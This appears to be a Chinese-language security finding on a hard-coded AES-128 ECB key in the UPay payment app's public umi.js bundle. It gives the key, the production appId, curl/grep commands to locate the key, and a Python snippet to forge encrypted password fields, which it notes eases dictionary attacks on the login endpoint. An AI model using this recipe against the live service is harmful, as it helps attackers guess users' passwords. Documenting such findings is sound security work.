# UPay 前端硬编码 AES 密钥（umi.js）

## 结论
`https://app.upay.ink/umi.js` 明文包含 16 字节常量 **`HelloWorldUpay00`**，
被 crypto-js 用于 AES 加密，作用于 `password` / `rePassword` / `confirmPassword` / `key`
四个字段。16 字节密钥 ⇒ AES-128；调用处未传 IV ⇒ ECB 模式、Pkcs7 填充。
生产 appId 为 `joz4QnND`。

## 为什么重要
- 传输层加密（"报文里看不到明文口令"）是假防护：密钥就在公开 JS 里。
- 拿到密钥后可以离线构造任意报文体 ⇒ 让在线口令校验/字典攻击不受前端加密阻碍。
- 同时可逆推登录/改密接口的字段契约（哪些字段被加密、base64 外壳、padding）。

## 复现
```bash
curl -sk --noproxy '*' 'https://app.upay.ink/umi.js' -o umi.js
grep -oaE '.{100}(AES|Pkcs7|Utf8).{100}' umi.js | head
```

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import base64
KEY = b'HelloWorldUpay00'
enc = lambda p: base64.b64encode(AES.new(KEY, AES.MODE_ECB).encrypt(pad(p.encode(), 16))).decode()
dec = lambda c: unpad(AES.new(KEY, AES.MODE_ECB).decrypt(base64.b64decode(c)), 16).decode()
print(enc('Test@12345'))
```

## 判据
把 `enc('任意串')` 作为 password 提交，服务端返回「口令错误」而非「参数格式错误」⇒ 封装契约正确。

## 失败原因
| 现象 | 根因 |
|---|---|
| 解出来是乱码 | 模式不是 ECB / 有 IV；或外壳是 hex 不是 base64 |
| 服务端报参数错误 | 构建已轮换密钥，需现取 |
| 完全没命中常量 | 密钥被拆分拼接或挪进异步 chunk |

## 边界
这是前端公开常量，不是"泄露的凭据"；不要把它写成"管理员密码泄露"。